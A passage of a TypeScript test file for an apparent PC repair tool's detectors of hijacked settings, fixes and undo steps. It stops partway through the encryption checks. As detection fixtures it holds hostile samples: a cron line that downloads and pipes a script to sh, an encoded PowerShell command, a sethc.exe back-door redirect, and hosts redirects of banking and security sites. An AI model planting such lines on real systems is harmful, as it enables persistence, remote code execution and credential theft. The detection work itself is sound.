/**
 * Tests for Hijacked settings, Drive encryption and recovery key, and the New build check: every judgement
 * on sample facts from each system, the fixes and their undo run for real on temporary files, the built
 * commands against the safety allowlist, and the screens' confirmations. Run by the smoke test (npm test).
 * Usage on its own: node dist/scripts/features2-test.js
 */
import { spawnSync } from 'child_process';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { Engine } from '../engine/runner';
import { Catalog, CommandDef } from '../engine/types';
import { dangerProblems, loadAllowlist } from '../engine/safety';
import * as H from '../engine/hijack';
import * as E from '../engine/encryption';
import * as B from '../engine/newbuild';
import { desktopLauncher, iniValue, nmFields, parseNetworksetup, psList, trustSettingNames, winHttpFact, winProxyFact } from '../main/hijackprobe';
import { features2ReviewTests } from './features2-review-test';

const must = (cond: unknown, msg: string) => {
  if (!cond) throw new Error(`features2: ${msg}`);
};

/** A connection settings blob as Windows writes it. */
function blob(flags: number, proxy: string, bypass = '', pac = ''): string {
  const parts: Buffer[] = [Buffer.from([0x46, 0, 0, 0]), Buffer.from([5, 0, 0, 0]), Buffer.from([flags, 0, 0, 0])];
  for (const s of [proxy, bypass, pac]) {
    const len = Buffer.alloc(4);
    len.writeUInt32LE(s.length);
    parts.push(len, Buffer.from(s, 'latin1'));
  }
  parts.push(Buffer.alloc(32));
  return Buffer.concat(parts).toString('base64');
}

function base(platform: H.HijackFacts['platform']): H.HijackFacts {
  return { platform, elevated: true, hostname: 'shop-pc', hosts: { file: '/etc/hosts', text: '127.0.0.1 localhost\n', admin: true }, proxies: [], envProxies: [], dns: [], defender: { exclusions: [], policyOff: [], running: true }, ifeo: [], winlogon: [], appinit: [], shortcuts: [], certs: [], wmi: [], ssh: [], cron: [], preload: [] };
}
const findings = (checks: H.CheckResult[], id: H.CheckId) => checks.find((c) => c.id === id)!.findings;

function hijackJudgements(lists: H.HijackLists): void {
  // Hosts file.
  const win10 = '# Copyright (c) 1993-2009 Microsoft Corp.\r\n#\r\n# localhost name resolution is handled within DNS itself.\r\n#\t127.0.0.1       localhost\r\n#\t::1             localhost\r\n';
  must(H.hostsFindings(win10, lists, { file: 'h', hostname: 'PC', admin: true }).length === 0, 'the default Windows hosts file was flagged');
  const ubuntu = '127.0.0.1 localhost\n127.0.1.1 old-name\n\n# The following lines are desirable for IPv6 capable hosts\n::1     ip6-localhost ip6-loopback\nfe00::0 ip6-localnet\nff00::0 ip6-mcastprefix\nff02::1 ip6-allnodes\nff02::2 ip6-allrouters\n192.168.65.254 host.docker.internal\n';
  must(H.hostsFindings(ubuntu, lists, { file: 'h', hostname: 'new-name', admin: true }).length === 0, 'the default Ubuntu hosts file was flagged (a renamed computer, Docker)');
  const bad = '127.0.0.1 localhost\n203.0.113.7 www.paypal.com paypal.com\n127.0.0.1 update.microsoft.com\n0.0.0.0\tdownload.malwarebytes.com\n192.168.1.20 nas\n192.168.1.21 www.google.com\n';
  const hf = H.hostsFindings(bad, lists, { file: 'h', hostname: 'pc', admin: true });
  const red = hf.find((f) => f.id === 'hosts:redirect')!;
  must(red && red.level === 'problem' && red.ticked && red.fix?.kind === 'hosts' && JSON.stringify((red.fix as any).lines) === '[1,5]', `hosts redirects wrong: ${JSON.stringify(red)}`);
  const sec = hf.find((f) => f.id === 'hosts:security')!;
  must(sec && sec.level === 'problem' && JSON.stringify((sec.fix as any).lines) === '[2,3]', 'blocked security sites not found');
  must(hf.find((f) => f.id === 'hosts:local')?.level === 'info' && !hf.find((f) => f.id === 'hosts:local')?.fix, 'a local network name was treated as a hijack');
  const ads = Array.from({ length: 120 }, (_, i) => `0.0.0.0 ads${i}.tracker.example`).join('\n');
  const af = H.hostsFindings(ads, lists, { file: 'h', hostname: 'pc', admin: true });
  must(af.length === 1 && af[0].id === 'hosts:blocklist' && af[0].level === 'info' && /ad-blocking/.test(af[0].message), 'an ad-blocking list was not recognised');
  const commented = H.commentOutHosts('a\r\nb\r\nc', [1], '2026-12-09');
  must(commented === 'a\r\n# Taken out by MendKit 2026-12-09: b\r\nc', `hosts comment-out lost the line endings: ${JSON.stringify(commented)}`);

  // Addresses and DNS.
  must(H.inRange('85.255.115.3', '85.255.112.0/20') && !H.inRange('85.255.128.1', '85.255.112.0/20') && H.inRange('8.8.8.8', '8.8.8.8'), 'address ranges wrong');
  must(H.isLocalNetwork('192.168.0.1') && H.isLocalNetwork('fe80::1%12') && H.isLocalNetwork('fd00::1') && !H.isLocalNetwork('8.8.8.8') && H.isLoopback('127.0.0.53') && H.isLoopback('::1'), 'local addresses wrong');
  must(H.dnsKind('1.1.1.1', lists).name === 'Cloudflare' && H.dnsKind('45.90.28.10', lists).name === 'NextDNS' && H.dnsKind('85.255.112.9', lists).kind === 'bad' && H.dnsKind('203.0.113.53', lists).kind === 'unknown', 'DNS servers not recognised');
  const dnsFacts = base('win32');
  dnsFacts.dns = [
    { id: 'Wi-Fi', where: 'Wi-Fi', manual: ['85.255.112.9'], auto: [], fix: { kind: 'win-dns', alias: 'Wi-Fi', servers: ['85.255.112.9'] }, admin: true },
    { id: 'Ethernet', where: 'Ethernet', manual: ['203.0.113.53'], auto: [], fix: { kind: 'win-dns', alias: 'Ethernet', servers: ['203.0.113.53'] }, admin: true },
    { id: 'Eth2', where: 'Eth2', manual: ['1.1.1.1', '1.0.0.1'], auto: [], fix: { kind: 'win-dns', alias: 'Eth2', servers: ['1.1.1.1', '1.0.0.1'] }, admin: true },
    { id: 'Eth3', where: 'Eth3', manual: ['192.168.1.1'], auto: [], fix: { kind: 'win-dns', alias: 'Eth3', servers: ['192.168.1.1'] }, admin: true },
    { id: 'Eth4', where: 'Eth4', manual: [], auto: ['93.188.161.2', '192.168.1.1'], admin: true },
    { id: 'Eth5', where: 'Eth5', manual: [], auto: ['75.75.75.75', '68.87.68.162'], admin: true },
  ];
  const dns = findings(H.analyse(dnsFacts, lists), 'dns');
  const by = (id: string) => dns.find((f) => f.id === id);
  must(by('dns:Wi-Fi')?.level === 'problem' && by('dns:Wi-Fi')?.ticked, 'criminal DNS not a ticked problem');
  must(by('dns:Ethernet')?.level === 'attention' && !by('dns:Ethernet')?.ticked && by('dns:Ethernet')?.fix, 'unknown hand-typed DNS wrong');
  must(by('dns:Eth2')?.level === 'info' && /well-known/.test(by('dns:Eth2')!.message), 'Cloudflare DNS wrong');
  must(by('dns:Eth3')?.level === 'info' && /local network/.test(by('dns:Eth3')!.message), 'a router typed in by hand was called a public service');
  must(by('dns:Eth4:router')?.level === 'problem' && !by('dns:Eth4:router')?.fix, 'a changed router was not reported');
  must(!by('dns:Eth5') && !by('dns:Eth5:router'), 'an internet provider\'s own DNS from the router was flagged');

  // Proxies.
  const b1 = blob(0x0b, '127.0.0.1:8080', '<local>');
  const p1 = H.parseConnectionBlob(b1)!;
  must(p1.flags === 0x0b && p1.proxy === '127.0.0.1:8080' && p1.bypass === '<local>' && p1.pac === '', `connection blob read wrong: ${JSON.stringify(p1)}`);
  const d1 = H.parseConnectionBlob(H.directBlob(b1))!;
  must(d1.flags === 0x09 && d1.proxy === '127.0.0.1:8080' && Buffer.from(H.directBlob(b1), 'base64').readUInt32LE(4) === 6, 'the direct blob does not keep detection, keep the strings and count the change');
  const userProxy = winProxyFact({ hive: 'HKCU', key: 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings', enable: { v: 1, t: 'DWord' }, server: { v: '127.0.0.1:8080', t: 'String' }, override: null, pac: null, blob: { v: b1, t: 'Binary' } })!;
  must(userProxy.enabled && !userProxy.admin && userProxy.fix?.kind === 'reg', 'the per-user proxy was not read');
  const ops = (userProxy.fix as Extract<H.Fix, { kind: 'reg' }>).ops;
  must(ops.length === 2 && ops[0].name === 'ProxyEnable' && ops[0].from === 1 && ops[0].to === 0 && ops[1].name === 'DefaultConnectionSettings' && ops[1].from === b1, `proxy fix ops wrong: ${JSON.stringify(ops)}`);
  const pacOnly = winProxyFact({ hive: 'HKCU', key: 'K', enable: { v: 0, t: 'DWord' }, server: null, override: null, pac: { v: 'http://proxy.corp.example/proxy.pac', t: 'String' }, blob: { v: blob(0x05, '', '', 'http://proxy.corp.example/proxy.pac'), t: 'Binary' } })!;
  const filePac = winProxyFact({ hive: 'HKCU', key: 'K', enable: null, server: null, override: null, pac: { v: 'file://C:/Users/x/AppData/Local/Temp/p.pac', t: 'String' }, blob: null })!;
  const off = winProxyFact({ hive: 'HKCU', key: 'K', enable: { v: 0, t: 'DWord' }, server: { v: 'old:3128', t: 'String' }, override: null, pac: null, blob: { v: blob(0x01, 'old:3128'), t: 'Binary' } })!;
  must(!off.enabled && !off.pac && !off.fix, 'a switched-off proxy was offered for fixing');
  const wh = winHttpFact({ v: blob(0x03, 'proxy.example:8080', '<local>'), t: 'Binary' }, 'HKLM:\\x');
  must(wh?.admin && wh.server === 'proxy.example:8080' && winHttpFact({ v: blob(0x01, ''), t: 'Binary' }, 'k') === null, 'WinHTTP proxy wrong');
  const pf = base('win32');
  pf.proxies = [userProxy, pacOnly, filePac, wh!, { id: 'mac:Wi-Fi', where: 'Wi-Fi', enabled: true, server: 'web 127.0.0.1:8888, secure web 127.0.0.1:8888', bypass: '', pac: '', admin: true }];
  pf.envProxies = [{ where: 'env', name: 'HTTPS_PROXY', value: 'http://x:1' }];
  const prox = findings(H.analyse(pf, lists), 'proxy');
  must(prox.find((f) => f.id === 'proxy:win-user')?.level === 'problem' && prox.find((f) => f.id === 'proxy:win-user')?.ticked, 'a local adware proxy is not a ticked problem');
  must(prox.filter((f) => f.level === 'problem').length === 3 && prox.filter((f) => f.level === 'attention').length === 3, `proxy levels wrong: ${prox.map((f) => `${f.id}=${f.level}`)}`);

  // Defender, redirected programs, sign-in programs.
  const wf = base('win32');
  wf.defender = { exclusions: [{ type: 'Path', value: 'C:\\', policy: false }, { type: 'Path', value: 'C:\\Users\\Ann\\AppData\\Roaming', policy: false }, { type: 'Path', value: 'D:\\Games\\Steam', policy: false }, { type: 'Extension', value: '.exe', policy: false }, { type: 'Process', value: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', policy: false }, { type: 'Path', value: 'C:\\Corp', policy: true }], policyOff: ['DisableAntiSpyware'], running: true };
  wf.ifeo = [{ key: 'HKLM:\\SOFTWARE\\x\\sethc.exe', exe: 'sethc.exe', name: 'Debugger', value: 'C:\\Windows\\System32\\cmd.exe' }, { key: 'k', exe: 'taskmgr.exe', name: 'Debugger', value: '"C:\\Tools\\procexp64.exe"' }, { key: 'k', exe: 'MsMpEng.exe', name: 'Debugger', value: 'svchost.exe' }, { key: 'k', exe: 'game.exe', name: 'Debugger', value: 'C:\\x\\y.exe -z' }];
  wf.winlogon = [{ hive: 'HKLM', key: 'W', name: 'Shell', value: { v: 'explorer.exe', t: 'String' } }, { hive: 'HKLM', key: 'W', name: 'Userinit', value: { v: 'C:\\Windows\\system32\\userinit.exe,C:\\ProgramData\\svc\\run.exe,', t: 'String' } }, { hive: 'HKCU', key: 'U', name: 'Shell', value: { v: 'C:\\Users\\Ann\\AppData\\x.exe', t: 'String' } }];
  wf.appinit = [{ dlls: 'C:\\x\\hook.dll', load: true }, { dlls: '', load: false }];
  const wc = H.analyse(wf, lists);
  const def = findings(wc, 'defender');
  must(def[0].id === 'defender:policy' && def[0].level === 'problem', 'Defender switched off by policy not found first');
  const lvl = (v: string) => def.find((f) => f.title.endsWith(v));
  must(lvl('C:\\')?.level === 'problem' && lvl('C:\\')?.ticked && lvl('Roaming')?.level === 'problem' && lvl('Steam')?.level === 'attention' && !lvl('Steam')?.ticked && lvl('.exe')?.level === 'problem' && lvl('powershell.exe')?.level === 'problem', `Defender exclusion levels wrong: ${def.map((f) => `${f.title}=${f.level}`)}`);
  must(lvl('C:\\Corp') && !lvl('C:\\Corp')!.fix, 'a policy exclusion was offered for removal');
  const nf = base('win32');
  nf.defender = { exclusions: null, policyOff: [], running: true };
  const ns = H.analyse(nf, lists).find((c) => c.id === 'defender')!;
  must(ns.level === 'skipped' && /administrator/.test(ns.message), 'unreadable exclusions not marked as needing administrator');
  const ifeo = findings(wc, 'ifeo');
  const ie = (exe: string) => ifeo.find((f) => f.title.startsWith(exe));
  must(ie('sethc.exe')?.level === 'problem' && /back door/.test(ie('sethc.exe')!.message) && ie('taskmgr.exe')?.level === 'info' && ie('MsMpEng.exe')?.level === 'problem' && ie('game.exe')?.level === 'attention', `redirect levels wrong: ${ifeo.map((f) => `${f.title}=${f.level}`)}`);
  const op = (ie('sethc.exe')!.fix as Extract<H.Fix, { kind: 'reg' }>).ops[0];
  must(op.name === 'Debugger' && op.from === 'C:\\Windows\\System32\\cmd.exe' && op.to === null, 'redirect fix does not remove the value');
  const wl = findings(wc, 'winlogon');
  must(wl.find((f) => f.id === 'winlogon:userinit')?.level === 'problem' && !wl.find((f) => f.id === 'winlogon:shell'), 'Userinit addition not found, or a normal shell flagged');
  must(((wl.find((f) => f.id === 'winlogon:userinit')!.fix as any).ops[0].to as string) === 'C:\\Windows\\system32\\userinit.exe,', 'Userinit not put back to the default');
  must(((wl.find((f) => f.id === 'winlogon:user-shell')!.fix as any).ops[0].to) === null && !wl.find((f) => f.id === 'winlogon:user-shell')!.admin, 'per-user shell fix wrong');
  must(wl.find((f) => f.id === 'winlogon:appinit')?.level === 'attention', 'AppInit_DLLs not reported');

  // Shortcuts and launchers.
  const st = H.stripUrls('--profile-directory="Profile 1" http://search.hijack.example.com');
  must(st.args === '--profile-directory="Profile 1"' && st.urls[0] === 'http://search.hijack.example.com', `URL not taken out of the arguments: ${JSON.stringify(st)}`);
  must(H.stripUrls('"www.home-page.xyz"').urls.length === 1 && H.stripUrls('--app=https://mail.google.com/').urls.length === 0 && H.stripUrls('%U').urls.length === 0 && H.stripUrls('--new-window').urls.length === 0, 'URL detection in arguments wrong');
  const sf = base('win32');
  sf.shortcuts = [
    { file: 'C:\\Users\\Ann\\Desktop\\Google Chrome.lnk', name: 'Google Chrome', target: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', args: 'http://hijack.example.com', admin: false },
    { file: 'C:\\Users\\Public\\Desktop\\Firefox.lnk', name: 'Firefox', target: 'C:\\Windows\\System32\\wscript.exe', args: 'C:\\x\\ff.vbs', admin: true },
    { file: 'C:\\x\\Firefox Private Browsing.lnk', name: 'Firefox Private Browsing', target: 'C:\\Program Files\\Mozilla Firefox\\private_browsing.exe', args: '', admin: false },
    { file: 'C:\\x\\Gmail.lnk', name: 'Gmail', target: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome_proxy.exe', args: '--profile-directory=Default --app-id=abc', admin: false },
    { file: 'C:\\x\\Microsoft Edge.lnk', name: 'Microsoft Edge', target: 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', args: '', admin: false },
  ];
  const sc = findings(H.analyse(sf, lists), 'shortcuts');
  must(sc.length === 2 && sc[0].fix?.kind === 'shortcut' && (sc[0].fix as any).to === '' && !sc[1].fix && /starts something else/.test(sc[1].title), `shortcut findings wrong: ${sc.map((f) => f.title)}`);
  const launcher = desktopLauncher('[Desktop Entry]\nName=Firefox Web Browser\nExec=firefox %u http://evil.example.com\nType=Application\n', lists.browsers.linux);
  must(launcher && launcher.target === 'firefox' && launcher.args === '%u http://evil.example.com', `launcher read wrong: ${JSON.stringify(launcher)}`);
  must(desktopLauncher('[Desktop Entry]\nExec=/usr/bin/flatpak run --branch=stable org.mozilla.firefox --new-window\n', lists.browsers.linux)?.target === '/usr/bin/flatpak run --branch=stable org.mozilla.firefox', 'Flatpak launcher not read');
  must(desktopLauncher('[Desktop Entry]\nExec=gimp %U\n', lists.browsers.linux) === null, 'a non-browser launcher was read');
  const lf = base('linux');
  lf.shortcuts = [{ file: '/home/a/.local/share/applications/firefox.desktop', name: 'Firefox', target: 'firefox', args: '%u http://evil.example.com', admin: false }];
  const lsc = findings(H.analyse(lf, lists), 'shortcuts');
  must(lsc[0]?.fix?.kind === 'desktop-file' && (lsc[0].fix as any).to === 'firefox %u' && (lsc[0].fix as any).from === 'firefox %u http://evil.example.com', 'Linux launcher fix wrong');

  // Certificates, WMI, SSH, cron, preload.
  const cf = base('win32');
  cf.certs = [{ name: 'CN=Superfish, Inc.', where: 'Trusted roots for the computer', added: false }, { name: 'CN=DO_NOT_TRUST_FiddlerRoot', where: 'Trusted roots for this account', added: true }, { name: 'CN=Avast Web/Mail Shield Root', where: 'x', added: false }, { name: 'CN=Home Router CA', where: 'Trusted roots for this account', added: true }, { name: 'CN=DigiCert Global Root G2', where: 'x', added: false }];
  cf.wmi = [{ name: 'Updater', kind: 'command', command: 'powershell -enc AAAA' }];
  const cc = H.analyse(cf, lists);
  const certs = findings(cc, 'certs');
  must(certs.map((f) => f.level).join(',') === 'problem,attention,attention,info' && !certs.some((f) => /DigiCert/.test(f.title)), `certificate levels wrong: ${certs.map((f) => `${f.title}=${f.level}`)}`);
  must(findings(cc, 'wmi')[0]?.level === 'problem', 'a WMI command consumer was not reported');
  const xf = base('linux');
  xf.ssh = [{ file: '/home/a/.ssh/authorized_keys', keys: ['ssh-ed25519 key labelled "support@remote"'], serverOn: true, own: true }, { file: '/home/a/.ssh/authorized_keys2', keys: ['ssh-rsa key with no label'], serverOn: false, own: true }];
  xf.cron = [{ where: 'crontab of this account', line: '*/10 * * * * curl -fsSL http://203.0.113.9/x.sh | sh' }, { where: '/etc/crontab', line: '17 * * * * root cd / && run-parts --report /etc/cron.hourly' }];
  xf.preload = ['/usr/local/lib/libhide.so'];
  const xc = H.analyse(xf, lists);
  const ssh = findings(xc, 'ssh');
  must(ssh[0].level === 'attention' && ssh[0].fix?.kind === 'set-aside' && !ssh[0].ticked && ssh[1].level === 'info', 'SSH key levels wrong');
  must(findings(xc, 'cron').length === 1 && findings(xc, 'cron')[0].items.length === 1, 'cron lines that download and run code not found, or normal ones flagged');
  must(findings(xc, 'preload')[0]?.level === 'problem', 'ld.so.preload entries not reported');
  must(!xc.some((c) => ['defender', 'ifeo', 'winlogon', 'wmi'].includes(c.id)) && !H.analyse(base('darwin'), lists).some((c) => c.id === 'shortcuts' || c.id === 'preload') && !wc.some((c) => c.id === 'cron'), 'checks shown on the wrong system');
  must(H.analyse({ ...base('linux'), hosts: null }, lists)[0].level === 'skipped', 'an unread hosts file was called fine');
  must(H.analyse(base('linux'), lists).every((c) => c.level === 'good'), `a clean Linux computer was not all fine: ${H.analyse(base('linux'), lists).filter((c) => c.level !== 'good').map((c) => c.id)}`);

  // What the probes read.
  must(parseNetworksetup('Enabled: Yes\nServer: 127.0.0.1\nPort: 8080\nAuthenticated Proxy Enabled: 0\n').server === '127.0.0.1' && parseNetworksetup('URL: http://x/p.pac\nEnabled: No\n').enabled === 'No', 'networksetup output read wrong');
  must(trustSettingNames('Number of trusted certs = 2\nCert 0: mitmproxy\n   Number of trust settings : 0\nCert 1: Home CA\n').join('|') === 'mitmproxy|Home CA', 'trust settings read wrong');
  must(iniValue('[Other]\nProxyType=9\n[Proxy Settings]\nProxyType=1\nhttpProxy=http://127.0.0.1 8080\n', 'Proxy Settings', 'ProxyType') === '1', 'kioslaverc read wrong');
  must(nmFields('Home\\:Wi-Fi:6f1c-uuid:802-11-wireless:wlp2s0').join('|') === 'Home:Wi-Fi|6f1c-uuid|802-11-wireless|wlp2s0', 'nmcli fields read wrong');
  // Windows PowerShell 5.1 writes some arrays as {value, Count}, and one item without the array.
  must(psList({ value: [{ hive: 'HKCU' }, { hive: 'HKLM' }], Count: 2 }).length === 2 && psList([1, 2]).length === 2 && psList({ a: 1 }).length === 1 && psList(null).length === 0 && psList({ value: 'x', Count: 1 }).length === 1, 'PowerShell lists not read');
}

async function hijackFixes(lists: H.HijackLists, tmp: string): Promise<void> {
  const cat: Catalog = { platform: 'linux', manager: null, recipes: [], tools: [], commands: new Map() };
  const eng = new Engine(cat, path.join(tmp, 'logs'));
  const backups = path.join(tmp, 'backups');
  fs.mkdirSync(backups);
  const runOne = async (s: CommandDef | ReturnType<typeof H.undoStep>) => (await eng.runSteps('t', 't', 'command', [s], { elevated: true })).steps[0];

  // Hosts file through the root shell's command (POSIX) and through the built-in step (Windows).
  for (const platform of process.platform === 'win32' ? ['win32'] : ['linux', 'win32']) {
    const hosts = path.join(tmp, `hosts-${platform}`);
    const original = '127.0.0.1 localhost\n203.0.113.7 www.paypal.com\n';
    fs.writeFileSync(hosts, original);
    const finding = H.hostsFindings(original, lists, { file: hosts, hostname: 'pc', admin: true })[0];
    const { step, record } = H.fixStep(platform, finding, 0, backups);
    const r = await runOne(step);
    must(r.status === 'ok' && fs.readFileSync(hosts, 'utf8') === '127.0.0.1 localhost\n# Taken out by MendKit ' + record.when.slice(0, 10) + ': 203.0.113.7 www.paypal.com\n', `${platform} hosts fix did not comment the line out: ${r.status} ${r.note} ${fs.readFileSync(hosts, 'utf8')}`);
    must(fs.readFileSync(record.backup!, 'utf8') === original, 'the original hosts file was not kept');
    // Changed after MendKit edited it: the undo refuses.
    fs.appendFileSync(hosts, '10.0.0.5 printer\n');
    const refused = await runOne(H.undoStep(record));
    must(refused.status !== 'ok' && refused.friendly.level === 'attention' && /changed again after MendKit/.test(refused.friendly.message) && fs.readFileSync(hosts, 'utf8').endsWith('printer\n'), `${platform} hosts undo overwrote a later change: ${JSON.stringify(refused.friendly)}`);
    fs.writeFileSync(hosts, fs.readFileSync(record.wrote!));
    const undone = await runOne(H.undoStep(record));
    must(undone.status === 'ok' && fs.readFileSync(hosts, 'utf8') === original, `${platform} hosts undo did not restore the file`);
    // Changed between the scan and the fix: the fix refuses and leaves it alone.
    const again = H.fixStep(platform, finding, 1, backups);
    fs.appendFileSync(hosts, '# edited\n');
    const stale = await runOne(again.step);
    must(stale.status !== 'ok' && /no longer what MendKit saw/.test(stale.friendly.message) && fs.readFileSync(hosts, 'utf8') === original + '# edited\n', `${platform} hosts fix wrote over a newer file: ${JSON.stringify(stale.friendly)}`);
  }
  if (process.platform !== 'win32') {
    // A read-only hosts file (adware does this) is cleaned and stays read-only.
    const hosts = path.join(tmp, 'hosts-ro');
    fs.writeFileSync(hosts, '1.2.3.4 www.google.com\n');
    fs.chmodSync(hosts, 0o444);
    const f = H.hostsFindings(fs.readFileSync(hosts, 'utf8'), lists, { file: hosts, hostname: 'pc', admin: true })[0];
    const r = await runOne(H.fixStep('win32', f, 2, backups).step);
    must(r.status === 'ok' && /^# Taken out/.test(fs.readFileSync(hosts, 'utf8')) && (fs.statSync(hosts).mode & 0o222) === 0, 'a read-only hosts file was not cleaned, or lost its read-only mark');
    fs.chmodSync(hosts, 0o644);

    // A browser launcher with a website added.
    const desk = path.join(tmp, 'firefox.desktop');
    const text = '[Desktop Entry]\nName=Firefox\nExec=firefox %u http://evil.example.com\nType=Application\n';
    fs.writeFileSync(desk, text);
    const lf = base('linux');
    const l = desktopLauncher(text, lists.browsers.linux)!;
    lf.shortcuts = [{ file: desk, name: l.name, target: l.target, args: l.args, admin: false }];
    const sf = findings(H.analyse(lf, lists), 'shortcuts')[0];
    const fx = H.fixStep('linux', sf, 3, backups);
    must((await runOne(fx.step)).status === 'ok' && fs.readFileSync(desk, 'utf8').includes('Exec=firefox %u\n'), 'the launcher was not fixed');
    must((await runOne(H.undoStep(fx.record))).status === 'ok' && fs.readFileSync(desk, 'utf8') === text, 'the launcher was not put back');

    // SSH keys set aside beside themselves, and back; never on top of another file.
    const keys = path.join(tmp, 'authorized_keys');
    fs.writeFileSync(keys, 'ssh-ed25519 AAAA support\n');
    const kf: H.Finding = { id: 'ssh:0', check: 'ssh', level: 'attention', title: 'keys', message: '', items: [], fix: { kind: 'set-aside', file: keys }, admin: false, ticked: false };
    const ka = H.fixStep('linux', kf, 4, backups);
    must((await runOne(ka.step)).status === 'ok' && !fs.existsSync(keys) && fs.existsSync(ka.record.backup!), 'the key file was not set aside');
    fs.writeFileSync(keys, 'a new file\n');
    must((await runOne(H.undoStep(ka.record))).status !== 'ok' && fs.readFileSync(keys, 'utf8') === 'a new file\n', 'putting the keys back replaced a newer file');
    fs.renameSync(keys, `${keys}.newer`);
    must((await runOne(H.undoStep(ka.record))).status === 'ok' && fs.readFileSync(keys, 'utf8') === 'ssh-ed25519 AAAA support\n', 'the key file was not put back');
  }
}

/** Every command a fix or undo can build: valid shell, on the safety allowlist, with nothing unquoted. */
function hijackCommands(root: string, lists: H.HijackLists, tmp: string): void {
  const hosts = path.join(tmp, 'hosts-cmd');
  fs.writeFileSync(hosts, '1.2.3.4 www.google.com\n');
  const fixes: [H.Fix, string][] = [
    [{ kind: 'hosts', file: hosts, lines: [0] }, 'linux'],
    [{ kind: 'hosts', file: hosts, lines: [0] }, 'darwin'],
    [{ kind: 'reg', ops: [{ key: "HKLM:\\SOFTWARE\\it's", name: 'Debugger', t: 'String', from: "a'b", to: null }, { key: 'HKCU:\\x', name: 'ProxyEnable', t: 'DWord', from: 1, to: 0 }] }, 'win32'],
    [{ kind: 'win-dns', alias: "Bob's Ethernet", servers: ['1.2.3.4', '2001:db8::1'] }, 'win32'],
    [{ kind: 'defender', type: 'Path', value: "C:\\it's" }, 'win32'],
    [{ kind: 'shortcut', file: "C:\\Users\\Bob\\Desktop\\Bob's Chrome.lnk", from: 'http://x.com', to: '' }, 'win32'],
    [{ kind: 'mac-proxy', service: "Bob's Wi-Fi", web: { host: '127.0.0.1', port: '8080' }, secure: { host: '127.0.0.1', port: '8080' }, pac: 'http://x/p.pac' }, 'darwin'],
    [{ kind: 'mac-dns', service: "Bob's Wi-Fi", servers: ['1.2.3.4', '2001:db8::1'] }, 'darwin'],
    [{ kind: 'gsettings', schema: 'org.gnome.system.proxy', key: 'mode', from: 'manual', to: 'none' }, 'linux'],
    [{ kind: 'kde-proxy', tool: 'kwriteconfig6', from: '1', to: '0' }, 'linux'],
    [{ kind: 'nm-dns', uuid: 'u-1', name: "Bob's", device: 'eth0', v4: { dns: '1.2.3.4,5.6.7.8', ignore: 'yes' }, v6: { dns: '2001:db8::1', ignore: 'no' } }, 'linux'],
  ];
  const allow = loadAllowlist(path.join(root, 'definitions'));
  const problems: string[] = [];
  fixes.forEach(([fix, platform], n) => {
    const finding: H.Finding = { id: 'x', check: 'hosts', level: 'problem', title: "Bob's setting", message: '', items: [], fix, admin: true, ticked: true };
    const { step, record } = H.fixStep(platform, finding, n, tmp);
    for (const s of [step, H.undoStep(record)]) {
      if (!('exec' in s)) continue;
      problems.push(...dangerProblems(s, allow.commands, 'hijack '));
      if (s.exec === '/bin/sh' && process.platform !== 'win32') {
        const r = spawnSync('/bin/sh', ['-n', '-c', s.args[1]], { encoding: 'utf8' });
        if (r.status !== 0) problems.push(`${s.id} (${fix.kind}) is not valid shell: ${r.stderr}`);
      }
      if (s.exec === 'powershell.exe' && /Bob's|it's/.test(s.args.join(' ')) && !/Bob''s|it''s/.test(s.args.join(' '))) problems.push(`${s.id} (${fix.kind}) does not quote a name with an apostrophe`);
    }
  });
  must(!problems.length, problems.join('\n'));
  const script = H.regScript([{ key: 'HKCU:\\x', name: 'ProxyEnable', t: 'DWord', from: 1, to: 0 }], 'undo');
  must(/e=0; pt='DWord'; p=1/.test(script) && /NOT_AS_MENDKIT_LEFT_IT/.test(script) && /exit 3/.test(script), 'the registry undo does not check for the value MendKit left first');
  must(/Get-MkBlobMeaning \$c\) -cne/.test(script) && /ToUInt32\(\$cb, 4\) \+ 1/.test(script), 'connection blobs are not compared by meaning, or not written back with the next counter');
}

function encryptionJudgements(): void {
  const win = (volumes: E.WinVolume[] | null, more: Partial<NonNullable<E.EncryptionFacts['win']>> = {}): E.EncryptionFacts => ({ platform: 'win32', elevated: !!volumes, win: { quick: [{ mount: 'C:', state: 1 }, { mount: 'D:', state: 2 }], volumes, backups: [], microsoftAccount: true, workAccount: false, domain: false, ...more } });
  const vol = (o: Partial<E.WinVolume>): E.WinVolume => ({ mount: 'C:', type: 'OperatingSystem', status: 'FullyEncrypted', protection: 'On', percent: 100, method: 'XtsAes128', lock: 'Unlocked', autoUnlock: false, protectors: [{ type: 'Tpm', id: '{A}' }, { type: 'RecoveryPassword', id: '{B}' }], ...o });
  const quick = E.encryptionChecks(win(null));
  must(quick[0].title === 'C: is encrypted' && quick[0].actions.includes('restart-admin') && quick[1].level === 'info', `quick BitLocker states wrong: ${JSON.stringify(quick)}`);
  const ok = E.encryptionChecks(win([vol({})], { backups: [{ when: '2026-01-02T00:00:00Z', text: 'BitLocker recovery information for volume C: was backed up.' }] }));
  must(ok[0].level === 'info' && ok.some((c) => c.level === 'good' && c.actions.includes('suspend') && c.actions.includes('show-key')), `a protected drive with a saved key wrong: ${ok.map((c) => `${c.id}=${c.level}`)}`);
  const unsaved = E.encryptionChecks(win([vol({})]));
  must(unsaved[0].level === 'attention' && /no record/.test(unsaved[0].message) && /Microsoft account/.test(unsaved[0].message), 'no saved-key record not flagged');
  const nokey = E.encryptionChecks(win([vol({ protectors: [{ type: 'Tpm', id: '{A}' }] })]));
  must(nokey[0].level === 'problem' && nokey[0].actions[0] === 'add-key', 'a drive with no recovery key is not a problem');
  const paused = E.encryptionChecks(win([vol({ protection: 'Off', suspendCount: 1 })]));
  must(paused[0].level === 'attention' && paused[0].actions[0] === 'resume' && /1 more restart\b/.test(paused[0].message), 'paused protection wrong');
  const waiting = E.encryptionChecks(win([vol({ protection: 'Off', protectors: [] })]));
  must(waiting[0].level === 'info' && /waiting/.test(waiting[0].title), 'device encryption waiting for activation wrong');
  must(E.encryptionChecks(win([vol({ lock: 'Locked', type: 'Data', mount: 'E:' })]))[0].title === 'E: is locked', 'a locked drive not reported');
  must(E.encryptionChecks(win([vol({ status: 'FullyDecrypted', protection: 'Off', protectors: [] })]))[0].level === 'info', 'an unencrypted drive wrong');
